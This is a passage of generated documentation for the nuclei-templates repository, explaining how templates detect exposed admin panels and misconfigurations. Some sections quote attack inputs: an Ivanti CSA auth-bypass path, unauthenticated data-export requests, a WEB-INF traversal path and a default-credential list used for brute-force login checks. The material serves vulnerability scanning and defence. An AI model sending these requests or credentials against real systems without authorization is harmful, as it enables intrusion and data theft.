- [http/misconfiguration/aem/aem-querybuilder-internal-path-read.yaml](http/misconfiguration/aem/aem-querybuilder-internal-path-read.yaml)
- [http/misconfiguration/aem/aem-secrets.yaml](http/misconfiguration/aem/aem-secrets.yaml)
- [http/misconfiguration/akamai/akamai-s3-cache-poisoning.yaml](http/misconfiguration/akamai/akamai-s3-cache-poisoning.yaml)
- [http/misconfiguration/ariang-debug-console.yaml](http/misconfiguration/ariang-debug-console.yaml)
- [http/misconfiguration/cookies-without-httponly.yaml](http/misconfiguration/cookies-without-httponly.yaml)
- [http/misconfiguration/cookies-without-secure.yaml](http/misconfiguration/cookies-without-secure.yaml)
- [http/misconfiguration/http-missing-security-headers.yaml](http/misconfiguration/http-missing-security-headers.yaml)
- [http/misconfiguration/ibm-websphere-xml.yaml](http/misconfiguration/ibm-websphere-xml.yaml)
- [http/misconfiguration/installer/flowise-installer.yaml](http/misconfiguration/installer/flowise-installer.yaml)
- [http/misconfiguration/mapproxy-file-read.yaml](http/misconfiguration/mapproxy-file-read.yaml)
- [http/misconfiguration/mingyu-xmlrpc-sock-adduser.yaml](http/misconfiguration/mingyu-xmlrpc-sock-adduser.yaml)
- [http/misconfiguration/missing-sri.yaml](http/misconfiguration/missing-sri.yaml)
- [http/misconfiguration/nginx/nginx-api-traversal.yaml](http/misconfiguration/nginx/nginx-api-traversal.yaml)
- [http/misconfiguration/nginx/nginx-status-403-bypass.yaml](http/misconfiguration/nginx/nginx-status-403-bypass.yaml)
- [http/misconfiguration/node-express-dev-env.yaml](http/misconfiguration/node-express-dev-env.yaml)
- [http/misconfiguration/portal-api-ssrf.yaml](http/misconfiguration/portal-api-ssrf.yaml)
- [http/misconfiguration/proxy/metadata-aws.yaml](http/misconfiguration/proxy/metadata-aws.yaml)
- [http/misconfiguration/servicenow-title-injection.yaml](http/misconfiguration/servicenow-title-injection.yaml)
- [http/misconfiguration/springboot/springboot-heapdump.yaml](http/misconfiguration/springboot/springboot-heapdump.yaml)
- [http/misconfiguration/weak-csp-detect.yaml](http/misconfiguration/weak-csp-detect.yaml)
- [http/technologies/dizquetv-detect.yaml](http/technologies/dizquetv-detect.yaml)
- [http/technologies/ivanti-epm-detect.yaml](http/technologies/ivanti-epm-detect.yaml)
- [http/vulnerabilities/other/prest-sqli-auth-bypass.yaml](http/vulnerabilities/other/prest-sqli-auth-bypass.yaml)
- [http/vulnerabilities/wordpress/wp-xmlrpc-pingback-detection.yaml](http/vulnerabilities/wordpress/wp-xmlrpc-pingback-detection.yaml)
- [http/vulnerabilities/yonyou/chanjet-gnremote-sqli.yaml](http/vulnerabilities/yonyou/chanjet-gnremote-sqli.yaml)
- [http/vulnerabilities/yonyou/chanjet-tplus-file-read.yaml](http/vulnerabilities/yonyou/chanjet-tplus-file-read.yaml)
- [http/vulnerabilities/yonyou/chanjet-tplus-fileupload.yaml](http/vulnerabilities/yonyou/chanjet-tplus-fileupload.yaml)
- [http/vulnerabilities/yonyou/chanjet-tplus-ufida-sqli.yaml](http/vulnerabilities/yonyou/chanjet-tplus-ufida-sqli.yaml)
- [http/vulnerabilities/yonyou/yonyou-filereceiveservlet-fileupload.yaml](http/vulnerabilities/yonyou/yonyou-filereceiveservlet-fileupload.yaml)
- [http/vulnerabilities/yonyou/yonyou-grp-u8-xxe.yaml](http/vulnerabilities/yonyou/yonyou-grp-u8-xxe.yaml)
- [http/vulnerabilities/yonyou/yonyou-nc-baseapp-deserialization.yaml](http/vulnerabilities/yonyou/yonyou-nc-baseapp-deserialization.yaml)
- [http/vulnerabilities/yonyou/yonyou-nc-grouptemplet-fileupload.yaml](http/vulnerabilities/yonyou/yonyou-nc-grouptemplet-fileupload.yaml)
- [http/vulnerabilities/yonyou/yonyou-nc-ncmessageservlet-rce.yaml](http/vulnerabilities/yonyou/yonyou-nc-ncmessageservlet-rce.yaml)
- [http/vulnerabilities/yonyou/yonyou-u8-crm-lfi.yaml](http/vulnerabilities/yonyou/yonyou-u8-crm-lfi.yaml)

</details>



This document describes the exposed panel detection and misconfiguration identification capabilities within the nuclei-templates repository. It covers the 1,342 exposed panel templates that identify publicly accessible administrative interfaces, login portals, and management consoles, as well as misconfiguration detection templates for HTTPS-to-HTTP redirects, public signup pages, and other security weaknesses.

For information about exploitable vulnerabilities in specific CMSs and applications, see [CMS-Specific Vulnerabilities](#3.4). For general HTTP/web application vulnerabilities, see [HTTP/Web Application Vulnerabilities](#3.2).

## Overview and Classification

The repository contains two primary categories for detecting security issues related to exposed services and misconfigurations:

1. **Exposed Panels**: Templates in `http/exposed-panels/` that detect login interfaces and administrative dashboards (1,342 templates)
2. **Misconfigurations**: Templates in `http/misconfiguration/` that identify configuration errors, insecure settings, and publicly accessible resources

```mermaid
graph TB
    subgraph "Detection Categories"
        EXPOSED[Exposed Panels<br/>1,342 Templates]
        MISCONFIG[Misconfigurations]
    end
    
    subgraph "Exposed Panel Types"
        ADMIN[Admin Panels<br/>gitea-login.yaml<br/>cyberpanel-panel.yaml]
        BACKUP[Backup Systems<br/>veeam-backup-manager-login.yaml]
        MONITORING[Monitoring Tools<br/>hyperplanning-panel.yaml]
        ENTERPRISE[Enterprise Apps<br/>skeepers-panel.yaml<br/>pronote-panel.yaml]
    end
    
    subgraph "Misconfiguration Types"
        REDIRECT[HTTPS Redirect<br/>https-to-http-redirect.yaml]
        PUBLIC[Public Access<br/>gitea-public-signup.yaml<br/>atlantis-dashboard.yaml]
        DEFAULTS[Default Credentials]
        EXPOSURE[Data Exposure<br/>CVE-2022-31260]
    end
    
    EXPOSED --> ADMIN
    EXPOSED --> BACKUP
    EXPOSED --> MONITORING
    EXPOSED --> ENTERPRISE
    
    MISCONFIG --> REDIRECT
    MISCONFIG --> PUBLIC
    MISCONFIG --> DEFAULTS
    MISCONFIG --> EXPOSURE
```

Sources: [http/exposed-panels/gitea-login.yaml:1-42](), [http/exposed-panels/cyberpanel-panel.yaml:1-36](), [http/misconfiguration/https-to-http-redirect.yaml:1-34](), [http/misconfiguration/gitea-public-signup.yaml:1-45]()

## Exposed Panel Detection Architecture

### Template Structure Pattern

Exposed panel templates follow a consistent structure for detecting administrative interfaces. The pattern typically includes:

```mermaid
graph LR
    REQUEST["HTTP GET Request<br/>path: /login, /admin"]
    MATCHERS["Matchers"]
    TITLE["Title Match"]
    BODY["Body Content"]
    STATUS["Status Code"]
    EXTRACTORS["Version Extractors"]
    
    REQUEST --> MATCHERS
    MATCHERS --> TITLE
    MATCHERS --> BODY
    MATCHERS --> STATUS
    MATCHERS --> EXTRACTORS
```

**Common Detection Pattern:**

| Component | Purpose | Example |
|-----------|---------|---------|
| `path` | Login page endpoint | `/user/login`, `/`, `/login.aspx` |
| `matchers` | Identify specific panel | Title text, body keywords, status codes |
| `extractors` | Extract version info | Regex patterns for version numbers |
| `severity` | Risk level | `info` (panels are informational) |

Sources: [http/exposed-panels/gitea-login.yaml:27-42](), [http/exposed-panels/cyberpanel-panel.yaml:22-36]()

### Example: Gitea Login Panel Detection

The Gitea panel detection template demonstrates the standard pattern:

```mermaid
graph TB
    SCAN["Scanner Reaches Target"]
    
    subgraph "gitea-login.yaml"
        PATH["GET /user/login"]
        MATCH1["Match: 'Powered by Gitea'"]
        MATCH2["Match: status_code == 200"]
        RESULT["Panel Detected"]
    end
    
    SCAN --> PATH
    PATH --> MATCH1
    PATH --> MATCH2
    MATCH1 --> RESULT
    MATCH2 --> RESULT
```

The template uses two key matchers defined in [http/exposed-panels/gitea-login.yaml:34-40]():

- **Word matcher**: Checks for "Powered by Gitea" string in response body
- **Status matcher**: Verifies 200 OK response

Sources: [http/exposed-panels/gitea-login.yaml:1-42](), [http/technologies/gitea-detect.yaml:1-44]()

### Panel Categories and Examples

#### Administration Panels

Templates for detecting web-based administrative interfaces:

| Panel Type | Template File | Detection Method |
|------------|---------------|------------------|
| Cyberpanel | `cyberpanel-panel.yaml` | Title regex: `<title>(.*)CyberPanel(.*)</title>` |
| Veeam Backup | `veeam-backup-manager-login.yaml` | Body contains "Veeam Backup Enterprise Manager : Login" |
| Quivr | `quivr-panel.yaml` | Title: "Quivr - Get a Second Brain" |
| Skeepers | `skeepers-panel.yaml` | Body contains "skeepers" and "login" |
| phpMyAdmin | `phpmyadmin-panel.yaml` | Body contains `alt="phpMyAdmin"` or `name="pma_username"` or `/pmahomme/` |

Sources: [http/exposed-panels/cyberpanel-panel.yaml:28-31](), [http/exposed-panels/veeam-backup-manager-login.yaml:31-34](), [http/exposed-panels/quivr-panel.yaml:25-27](), [http/exposed-panels/phpmyadmin-panel.yaml:1-65]()

#### Educational/Enterprise Panels

Specialized panels for educational and enterprise systems:

| System | Template | Key Identifier |
|--------|----------|----------------|
| HYPERPLANNING | `hyperplanning-panel.yaml` | Server header: "HYPERPLANNING" |
| PRONOTE | `pronote-panel.yaml` | Title/content: "PRONOTE" |
| Adapt Authoring | `adapt-panel.yaml` | Title: "Adapt authoring tool" |
| Actifio | `actifio-panel.yaml` | Title: "Actifio Resource Center" |
| Authentik | `authentik-panel.yaml` | Body contains `<title>authentik</title>` or `window.authentik` or `authentik.css`, or favicon hash `-178113786` |

Sources: [http/exposed-panels/hyperplanning-panel.yaml:25-35](), [http/exposed-panels/pronote-panel.yaml:25-35](), [http/exposed-panels/authentik-panel.yaml:1-41]()

#### Monitoring and Analytics

Detection templates for monitoring dashboards:

```mermaid
graph TB
    subgraph "Detection Targets"
        HUBBLE["hubble-detect.yaml<br/>Title: 'Hubble UI'"]
        LOCALAI["localai-detect.yaml<br/>Logo: 'LocalAI Logo'"]
        NPERF["nperf-server-detect.yaml<br/>Header: 'nPerf/'"]
        ATLANTIS["atlantis-dashboard.yaml<br/>Body: Repository/Project/Workspace"]
    end
    
    subgraph "Detection Results"
        INFO["severity: info"]
        EXPOSURE["Some marked as medium<br/>exposure risk"]
    end
    
    HUBBLE --> INFO
    LOCALAI --> INFO
    NPERF --> INFO
    ATLANTIS --> EXPOSURE
```

Sources: [http/technologies/hubble-detect.yaml:1-30](), [http/technologies/localai-detect.yaml:1-33](), [http/misconfiguration/atlantis-dashboard.yaml:1-39]()

## Misconfiguration Detection

### HTTPS-to-HTTP Redirect Detection

The `https-to-http-redirect.yaml` template identifies when HTTPS connections are incorrectly redirected to HTTP, causing downgrade attacks:

```mermaid
graph TB
    HTTPS["HTTPS Request<br/>https://target"]
    
    subgraph "Detection Logic"
        METHOD1["Redirect Header Check"]
        METHOD2["Meta Refresh Check"]
        
        LOC["Location header starts with 'http://'"]
        STATUS["Status in [300-303, 307-308]"]
        META["Meta http-equiv refresh to http://"]
    end
    
    VULN["Misconfiguration Detected"]
    
    HTTPS --> METHOD1
    HTTPS --> METHOD2
    
    METHOD1 --> LOC
    METHOD1 --> STATUS
    LOC --> VULN
    STATUS --> VULN
    
    METHOD2 --> META
    META --> VULN
```

The template implements two detection methods in [http/misconfiguration/https-to-http-redirect.yaml:20-33]():

**Method 1: HTTP Redirect Headers**
- Checks if `Location` header starts with `http://`
- Validates request originated from `https://`
- Confirms redirect status codes (300, 301, 302, 303, 307, 308)

**Method 2: Meta Refresh Tags**
- Detects HTML meta refresh redirects: `<meta http-equiv="refresh" content="0; url=http://"`
- Validates HTTPS origin and 200 response

Sources: [http/misconfiguration/https-to-http-redirect.yaml:1-34]()

### Public Signup/Registration Misconfigurations

The `gitea-public-signup.yaml` template identifies instances where public registration is enabled when it should be restricted:

```mermaid
graph LR
    REQ["GET /user/sign_up"]
    
    subgraph "Positive Indicators"
        GITEA["Contains: 'Powered by Gitea'"]
        REGISTER["Contains: 'Register -'"]
    end
    
    subgraph "Negative Indicator"
        DISABLED["Does NOT contain:<br/>'Registration is disabled'"]
    end
    
    VULN["Public Signup Enabled<br/>severity: high"]
    
    REQ --> GITEA
    REQ --> REGISTER
    REQ --> DISABLED
    
    GITEA --> VULN
    REGISTER --> VULN
    DISABLED --> VULN
```

This misconfiguration is marked as `severity: high` because it allows arbitrary users to create accounts and potentially access private repositories. The detection logic in [http/misconfiguration/gitea-public-signup.yaml:28-39]() uses negative matching to confirm the registration is NOT disabled.

Sources: [http/misconfiguration/gitea-public-signup.yaml:1-45]()

### Dashboard Exposure

The `atlantis-dashboard.yaml` template detects publicly exposed Atlantis (Terraform automation) dashboards:

**Detection Criteria:**
- Body contains three key elements: `<span>Repository</span>`, `<span>Project</span>`, `<span>Workspace</span>`
- Status code 200
- Marked as `severity: medium` due to exposure risk

The template metadata includes fingerprint detection via [http/misconfiguration/atlantis-dashboard.yaml:14-15]():
- Shodan query: `http.favicon.hash:"-1706783005"`
- FOFA query: `icon_hash=-1706783005`

Sources: [http/misconfiguration/atlantis-dashboard.yaml:1-39]()

### Security Header Misconfigurations

Templates exist to detect missing or weak security headers, which can lead to various client-side attacks.

#### Missing Security Headers

The `http-missing-security-headers.yaml` template checks for the absence of critical HTTP security headers:

```mermaid
graph TD
    REQ[("GET {{BaseURL}}")]
    
    subgraph "Missing Headers Check"
        STS["!regex('(?i)strict-transport-security', header)"]
        CSP["!regex('(?i)content-security-policy', header)"]
        PP["!regex('(?i)permissions-policy', header)"]
        XFO["!regex('(?i)x-frame-options', header)"]
        XCTO["!regex('(?i)x-content-type-options', header)"]
        XPDCP["!regex('(?i)x-permitted-cross-domain-policies', header)"]
        RP["!regex('(?i)referrer-policy', header)"]
        COEP["!regex('(?i)cross-origin-embedder-policy', header)"]
        COOP["!regex('(?i)cross-origin-opener-policy', header)"]
        CORP["!regex('(?i)cross-origin-resource-policy', header)"]
        MCT["!regex('(?i)content-type:', header)"]
        CTCS["regex('(?i)content-type:\\s*text/html', header) AND !regex('(?i)content-type:.*charset=', header)"]
    end
    
    REQ --> STS
    REQ --> CSP
    REQ --> PP
    REQ --> XFO
    REQ --> XCTO
    REQ --> XPDCP
    REQ --> RP
    REQ --> COEP
    REQ --> COOP
    REQ --> CORP
    REQ --> MCT
    REQ --> CTCS
    
    STS --> RESULT[("Missing Security Header (info)")]
    CSP --> RESULT
    PP --> RESULT
    XFO --> RESULT
    XCTO --> RESULT
    XPDCP --> RESULT
    RP --> RESULT
    COEP --> RESULT
    COOP --> RESULT
    CORP --> RESULT
    MCT --> RESULT
    CTCS --> RESULT
```

This template uses DSL matchers to check for the absence of various headers, ensuring the status code is not a redirect [http/misconfiguration/http-missing-security-headers.yaml:28-100]().

Sources: [http/misconfiguration/http-missing-security-headers.yaml:1-109]()

#### Weak Content Security Policy (CSP)

The `weak-csp-detect.yaml` template identifies misconfigured CSP directives that might weaken protection against XSS attacks:

```mermaid
graph TD
    REQ[("GET {{BaseURL}}")]
    
    subgraph "Weak CSP Checks"
        MSC["Missing script-src or default-src"]
        MOS["Missing object-src or default-src"]
        USSC["Unsafe script-src directives (unsafe-inline, *, data:, blob:)"]
        USDS["Unsafe default-src directives (unsafe-inline, *, data:, blob:)"]
    end
    
    REQ --> MSC
    REQ --> MOS
    REQ --> USSC
    REQ --> USDS
    
    MSC --> RESULT[("Weak CSP Detected (info)")]
    MOS --> RESULT
    USSC --> RESULT
    USDS --> RESULT
```

The template uses DSL matchers to identify specific patterns in the `Content-Security-Policy` header that indicate a weak configuration [http/misconfiguration/weak-csp-detect.yaml:28-58]().

Sources: [http/misconfiguration/weak-csp-detect.yaml:1-65]()

#### Missing Subresource Integrity (SRI)

The `missing-sri.yaml` template checks for external scripts and stylesheets that lack the Subresource Integrity (SRI) attribute:

```mermaid
graph TD
    REQ[("GET {{BaseURL}}/")]
    
    subgraph "SRI Check"
        SCRIPT_SRC_NO_INTEGRITY["//script[contains(@src,'//') and not(matches(translate(@integrity,...), '^sha(256|384|512)-'))]"]
        SCRIPT_SRC_MISSING_OR_WEAK_INTEGRITY["//script[contains(@src, '//') and (not(@integrity) or not(matches(translate(@integrity,...), '^sha(256|384|512)-')))]"]
        LINK_HREF_MISSING_OR_WEAK_INTEGRITY["//link[@rel='stylesheet' and contains(@href, '//') and (not(@integrity) or not(matches(translate(@integrity,...), '^sha(256|384|512)-')))]"]
    end
    
    REQ --> SCRIPT_SRC_NO_INTEGRITY
    REQ --> SCRIPT_SRC_MISSING_OR_WEAK_INTEGRITY
    REQ --> LINK_HREF_MISSING_OR_WEAK_INTEGRITY
    
    SCRIPT_SRC_NO_INTEGRITY --> RESULT[("Missing SRI (info)")]
    SCRIPT_SRC_MISSING_OR_WEAK_INTEGRITY --> RESULT
    LINK_HREF_MISSING_OR_WEAK_INTEGRITY --> RESULT
```

This template uses XPath matchers to analyze the HTML body for `<script>` and `<link rel='stylesheet'>` tags that load external resources but do not have a valid `integrity` attribute [http/misconfiguration/missing-sri.yaml:26-31]().

Sources: [http/misconfiguration/missing-sri.yaml:1-44]()

### Cookie Misconfigurations

Templates also exist to detect insecure cookie settings.

#### Cookies without HttpOnly

The `cookies-without-httponly.yaml` template identifies cookies that are missing the `HttpOnly` attribute:

```mermaid
graph TD
    HTTP_REQ[("HTTP GET {{BaseURL}}")]
    JS_EXEC[("JavaScript Execution")]
    
    HTTP_REQ --> JS_EXEC
    
    subgraph "JavaScript Logic"
        GET_HEADERS["template.http_all_headers"]
        FILTER_SET_COOKIE["Filter lines starting with 'set-cookie:'"]
        FILTER_NON_HTTPONLY["Filter lines not containing 'httponly'"]
        EXTRACT_COOKIE_NAMES["Extract cookie names"]
    end
    
    JS_EXEC --> GET_HEADERS
    GET_HEADERS --> FILTER_SET_COOKIE
    FILTER_SET_COOKIE --> FILTER_NON_HTTPONLY
    FILTER_NON_HTTPONLY --> EXTRACT_COOKIE_NAMES
    
    EXTRACT_COOKIE_NAMES --> RESULT[("Cookies without HttpOnly (info)")]
```

This template uses a `flow` to first make an HTTP request and then execute JavaScript code to parse the `Set-Cookie` headers and identify cookies without the `HttpOnly` flag [http/misconfiguration/cookies-without-httponly.yaml:24-54]().

Sources: [http/misconfiguration/cookies-without-httponly.yaml:1-54]()

### Source File Exposure

The `ibm-websphere-xml.yaml` template detects the exposure of application-specific files, such as `web.xml`, in IBM WebSphere Application Server:

```mermaid
graph TD
    REQ[("GET {{BaseURL}}/iojs/%2e/WEB-INF/web.xml")]
    
    subgraph "Detection Logic"
        STATUS_200["Status Code == 200"]
        BODY_WORDS["Body contains '</web-app>' AND '<servlet>'"]
    end
    
    REQ --> STATUS_200
    REQ --> BODY_WORDS
    
    STATUS_200 & BODY_WORDS --> RESULT[("IBM WebSphere Application - Source File Exposure (medium)")]
```

This template attempts to access a known sensitive file path and checks for a 200 status code and specific XML tags in the response body [http/misconfiguration/ibm-websphere-xml.yaml:24-31]().

Sources: [http/misconfiguration/ibm-websphere-xml.yaml:1-35]()

### Spring Boot Heap Dump Exposure

The `springboot-heapdump.yaml` template identifies exposed Spring Boot Actuator heap dumps, which can contain sensitive information:

```mermaid
graph TD
    REQ1[("GET /{{str}}")]
    REQ2[("GET /heapdump")]
    REQ3[("GET /actuator/heapdump")]
    
    subgraph "Detection Logic"
        NO_GZIP_BODY1["!contains(hex_encode(body_1), '1f8b080000000000')"]
        GZIP_BODY2["contains(hex_encode(body_2), '1f8b080000000000')"]
        GZIP_BODY3["contains(hex_encode(body_3), '1f8b080000000000')"]
        JAVA_PROFILE_BODY2["contains(hex_encode(body_2), '4a4156412050524f46494c45') || contains(hex_encode(body_2), '4850524f46')"]
        JAVA_PROFILE_BODY3["contains(hex_encode(body_3), '4a4156412050524f46494c45') || contains(hex_encode(body_3), '4850524f46')"]
    end
    
    REQ1 & REQ2 & REQ3 --> NO_GZIP_BODY1
    REQ2 --> GZIP_BODY2
    REQ3 --> GZIP_BODY3
    REQ2 --> JAVA_PROFILE_BODY2
    REQ3 --> JAVA_PROFILE_BODY3
    
    (NO_GZIP_BODY1 AND GZIP_BODY2) OR (NO_GZIP_BODY1 AND GZIP_BODY3) OR (JAVA_PROFILE_BODY2 OR JAVA_PROFILE_BODY3) --> RESULT[("Spring Boot Actuator - Heap Dump Detection (critical)")]
```

This template sends multiple requests to common heap dump paths and uses DSL matchers to identify GZIP magic bytes (`1f8b080000000000`) or specific Java profile strings in the response body, indicating a heap dump [http/misconfiguration/springboot/springboot-heapdump.yaml:35-51](). The `max-size` parameter is set to `2097152` (2MB) to limit the response size for efficiency [http/misconfiguration/springboot/springboot-heapdump.yaml:29]().

Sources: [http/misconfiguration/springboot/springboot-heapdump.yaml:1-52]()

## Metadata Export and Data Leakage

### CVE-Based Misconfiguration Examples

Several CVEs demonstrate misconfigurations that expose sensitive data:

#### CVE-2024-1380: Query Log Export

WordPress Relevanssi plugin allows unauthenticated query log export through [http/cves/2024/CVE-2024-1380.yaml:31-36]():

```mermaid
graph LR
    POST["POST /wp-admin/admin-ajax.php"]
    PAYLOAD["action=&relevanssi_export=1"]
    RESPONSE["CSV file with:<br/>- user_id<br/>- session_id"]
    
    POST --> PAYLOAD
    PAYLOAD --> RESPONSE
```

Sources: [http/cves/2024/CVE-2024-1380.yaml:1-45]()

#### CVE-2022-31260: Metadata Export

ResourceSpace allows unauthorized metadata export via [http/cves/2022/CVE-2022-31260.yaml:35-37]():

```
GET /pages/csv_export_results_metadata.php?k=zulu&personaldata=0&allavailable=true&submit=1
```

The detection checks for CSV export responses containing `pagename="csv_export_results_metadata"`.

Sources: [http/cves/2022/CVE-2022-31260.yaml:1-45]()

## Detection Methodology Matrix

### Technology Detection Integration

Many exposed panels are detected through technology fingerprinting first, then specific panel templates:

| Detection Phase | Method | Template Examples |
|----------------|--------|-------------------|
| **Phase 1: Technology** | Favicon hash, headers, body content | `favicon-detect.yaml`, `tech-detect.yaml` |
| **Phase 2: Panel Specific** | Login page patterns | `gitea-login.yaml`, `cyberpanel-panel.yaml` |
| **Phase 3: Version** | Regex extraction | Version patterns in headers/body |

Sources: [http/technologies/favicon-detect.yaml:1-50](), [http/technologies/tech-detect.yaml:1-100]()

### Common Detection Patterns

```mermaid
graph TB
    subgraph "Matcher Types"
        WORD["Word Matcher<br/>Specific strings in body"]
        DSL["DSL Matcher<br/>Complex logic with status_code"]
        REGEX["Regex Matcher<br/>Pattern matching"]
        STATUS["Status Matcher<br/>HTTP codes"]
    end
    
    subgraph "Typical Combinations"
        COMBO1["Word + Status<br/>Most common"]
        COMBO2["DSL (multiple conditions)<br/>Complex detection"]
        COMBO3["Regex + Word<br/>Version extraction"]
    end
    
    WORD --> COMBO1
    STATUS --> COMBO1
    
    DSL --> COMBO2
    
    REGEX --> COMBO3
    WORD --> COMBO3
```

**Pattern Examples:**

1. **Simple Word + Status** [http/exposed-panels/cyberpanel-panel.yaml:28-35]():
```yaml
matchers:
  - type: regex
    part: body
    regex: "<title>(.*)CyberPanel(.*)</title>"
  - type: status
    status: [200]
```

2. **DSL with Multiple Conditions** [http/misconfiguration/https-to-http-redirect.yaml:22-26]():
```yaml
matchers:
  - type: dsl
    dsl:
      - 'startswith(tolower(location), "http://")'
      - 'startswith(tostring(BaseURL), "https://")'
      - 'status_code in [300,301,302,303,307,308]'
    condition: and
```

3. **Contains_any for Variants** [http/technologies/hubble-detect.yaml:27-29]():
```yaml
dsl:
  - 'contains_any(to_lower(body), "<title>hubble ui enterprise", "<title>hubble ui")'
```

Sources: [http/exposed-panels/cyberpanel-panel.yaml:27-35](), [http/misconfiguration/https-to-http-redirect.yaml:20-33]()

## Shodan and FOFA Integration

Exposed panel templates include metadata for external search engine queries:

```mermaid
graph LR
    TEMPLATE["Template Metadata"]
    
    subgraph "Search Engines"
        SHODAN["Shodan Queries<br/>http.title, http.favicon.hash"]
        FOFA["FOFA Queries<br/>app, title, icon_hash"]
        GOOGLE["Google Dorks<br/>intitle"]
    end
    
    subgraph "Query Types"
        TITLE["Title-based:<br/>http.title:'Panel Name'"]
        FAVICON["Favicon-based:<br/>hash:'-1706783005'"]
        HTML["HTML-based:<br/>body='specific string'"]
    end
    
    TEMPLATE --> SHODAN
    TEMPLATE --> FOFA
    TEMPLATE --> GOOGLE
    
    SHODAN --> TITLE
    SHODAN --> FAVICON
    FOFA --> HTML
```

**Example Queries from Templates:**

| Template | Shodan Query | FOFA Query |
|----------|--------------|------------|
| gitea-login | `html:"Powered by Gitea Version"` | `title="gitea"` |
| atlantis-dashboard | `http.favicon.hash:"-1706783005"` | `icon_hash=-1706783005` |
| cyberpanel-panel | `html:"cyberpanel"` | `app="Cyberpanel"` |
| veeam-backup-manager | `title:"veeam backup enterprise manager"` | `title="veeam backup enterprise manager"` |
| phpmyadmin-panel | `http.title:"phpMyAdmin"` | `title="phpmyadmin"` |
| authentik-panel | `http.favicon.hash:-178113786` | N/A |

Sources: [http/exposed-panels/gitea-login.yaml:17-24](), [http/misconfiguration/atlantis-dashboard.yaml:14-15](), [http/exposed-panels/cyberpanel-panel.yaml:16-17](), [http/exposed-panels/phpmyadmin-panel.yaml:16-25](), [http/exposed-panels/authentik-panel.yaml:13]()

## Template Severity Classification

### Severity Distribution

```mermaid
graph TB
    subgraph "Exposed Panels"
        INFO1["severity: info<br/>Most panels<br/>Informational only"]
    end
    
    subgraph "Misconfigurations"
        CRITICAL["severity: critical<br/>CVE-2024-8963<br/>springboot-heapdump"]
        HIGH["severity: high<br/>gitea-public-signup"]
        MEDIUM["severity: medium<br/>atlantis-dashboard<br/>CVE-2022-31260<br/>ibm-websphere-xml"]
        INFO2["severity: info<br/>https-to-http-redirect<br/>missing-sri<br/>http-missing-security-headers<br/>weak-csp-detect<br/>cookies-without-httponly"]
    end
    
    RATIONALE["Rationale:<br/>Panels are just detection<br/>Misconfigs have exploitability"]
    
    INFO1 --> RATIONALE
    CRITICAL --> RATIONALE
    HIGH --> RATIONALE
    MEDIUM --> RATIONALE
    INFO2 --> RATIONALE
```

**Severity Guidelines:**

- **info**: Panel detection without active vulnerability, or minor misconfigurations.
- **medium**: Misconfiguration exposing data or functionality.
- **high**: Public access allowing unauthorized actions.
- **critical**: Exploitable vulnerabilities with high impact.

Sources: [http/exposed-panels/gitea-login.yaml:6](), [http/misconfiguration/gitea-public-signup.yaml:6](), [http/cves/2024/CVE-2024-8963.yaml:6](), [http/misconfiguration/springboot/springboot-heapdump.yaml:6](), [http/misconfiguration/ibm-websphere-xml.yaml:6](), [http/misconfiguration/missing-sri.yaml:6](), [http/misconfiguration/http-missing-security-headers.yaml:6](), [http/misconfiguration/weak-csp-detect.yaml:6](), [http/misconfiguration/cookies-without-httponly.yaml:6]()

## Path Traversal in Panels

Some misconfiguration templates detect path traversal vulnerabilities in administrative interfaces:

### CVE-2024-8963: Ivanti CSA

The template detects path traversal to access restricted admin functions via [http/cves/2024/CVE-2024-8963.yaml:35-36]():

```
GET /client/index.php%3F.php/gsb/users.php
```

The URL encoding (`%3F` for `?`) bypasses authentication checks, exposing the user management interface.

Sources: [http/cves/2024/CVE-2024-8963.yaml:1-51]()

### CVE-2024-4841: LoLLMS Path Prediction

This CVE demonstrates subfolder prediction via path traversal in [http/cves/2024/CVE-2024-4841.yaml:33-38]():

```json
POST /add_reference_to_local_model
{"path":"\\Users"}
```

The vulnerability allows attackers to enumerate file system structure by testing paths and analyzing responses.

Sources: [http/cves/2024/CVE-2024-4841.yaml:1-63]()

## Default Credentials Detection

The `http/default-logins/` directory contains templates specifically designed to check for default credentials on various services and panels. These templates often use `payloads` with common usernames and passwords in combination with `attack: pitchfork` to test multiple combinations efficiently.

```mermaid
graph TD
    PANEL_DETECTED[("Panel Detected<br/>e.g., IBM MobileFirst Foundation")]
    
    subgraph "Default Credential Check (ibm-mfp-default-login.yaml)"
        HTTP_REQUEST["HTTP GET /mfpadmin/management-apis/2.0/runtimes"]
        AUTH_HEADER["Authorization: Basic {{base64(username + ':' + password)}}"]
        PAYLOADS["username: admin, demo, appcenteradmin, root<br/>password: admin, demo, admin, passw0rd"]
        ATTACK_TYPE["attack: pitchfork"]
        MATCHERS["Status 200 AND Body contains 'productVersion' AND 'synchronizationStatus' AND 'management-apis'"]
    end
    
    PANEL_DETECTED --> HTTP_REQUEST
    HTTP_REQUEST --> AUTH_HEADER
    AUTH_HEADER --> PAYLOADS
    PAYLOADS --> ATTACK_TYPE
    ATTACK_TYPE --> MATCHERS
    
    MATCHERS --> DEFAULT_CREDENTIALS_FOUND[("Default Credentials Found (critical)")]
```

The `ibm-mfp-default-login.yaml` template is an example of this, attempting to authenticate with a list of common default credentials for IBM MobileFirst Foundation Operations Console [http/default-logins/ibm/ibm-mfp-default-login.yaml:25-44](). The `pitchfork` attack strategy ensures that each username is tested with its corresponding password from the defined lists.

Sources: [http/default-logins/ibm/ibm-mfp-default-login.yaml:1-72]()

## Cross-References and Related Detection

### Technology Detection Foundation

Many exposed panels are first identified through general technology detection:

| Technology Template | Related Panel Templates |
|--------------------|-----------------------|
| `gitea-detect.yaml` | `gitea-login.yaml`, `gitea-public-signup.yaml` |
| `wordpress` plugins | Various WP admin panels |
| `bigip-config-utility-detect.yaml` | BIG-IP configuration interface |

Sources: [http/technologies/gitea-detect.yaml:1-44](), [http/technologies/bigip-config-utility-detect.yaml:1-41]()

### WordPress Plugin and Theme Detection

The repository includes extensive WordPress detection capabilities via helper wordlists:

- **Plugins**: 8,500+ entries in [helpers/wordlists/wordpress-plugins.txt:1-100]()
- **Themes**: 4,000+ entries in [helpers/wordlists/wordpress-themes.txt:1-100]()

These wordlists feed into panel detection and misconfiguration identification for WordPress installations.

Sources: [helpers/wordlists/wordpress-plugins.txt:1-500](), [helpers/wordlists/wordpress-themes.txt:1-500]()

## Template Update Tracking

The `.new-additions` file tracks recently added exposed panel templates:

**Recent Additions** [.new-additions:46-50]():
- `apache-mod-cluster-exposure.yaml`
- `commvault-panel.yaml`
- `hoobs-panel.yaml`
- `kong-manager-exposure.yaml`
- `thingsboard-panel.yaml`

This file is maintained by GitHub Actions workflows to provide visibility into new detection capabilities.

Sources: [.new-additions:1-64]()

## Integration with Cloud Services

